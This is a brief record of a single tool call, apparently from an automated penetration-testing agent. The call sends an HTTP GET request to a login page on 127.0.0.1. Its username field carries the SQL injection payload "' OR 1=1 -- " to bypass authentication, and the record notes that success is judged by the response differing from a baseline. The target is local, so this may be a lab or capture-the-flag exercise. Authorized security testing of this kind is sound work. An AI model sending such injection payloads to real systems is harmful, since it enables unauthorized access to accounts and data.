# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, success when HTTP 200 response differs from baseline; if still login failure, mark payload fail","directly_call_identifier":"sqli_or_1_eq_1_noquote","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"username=' OR 1=1 -- \u0026password=anything","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32841/index.php"}}
```

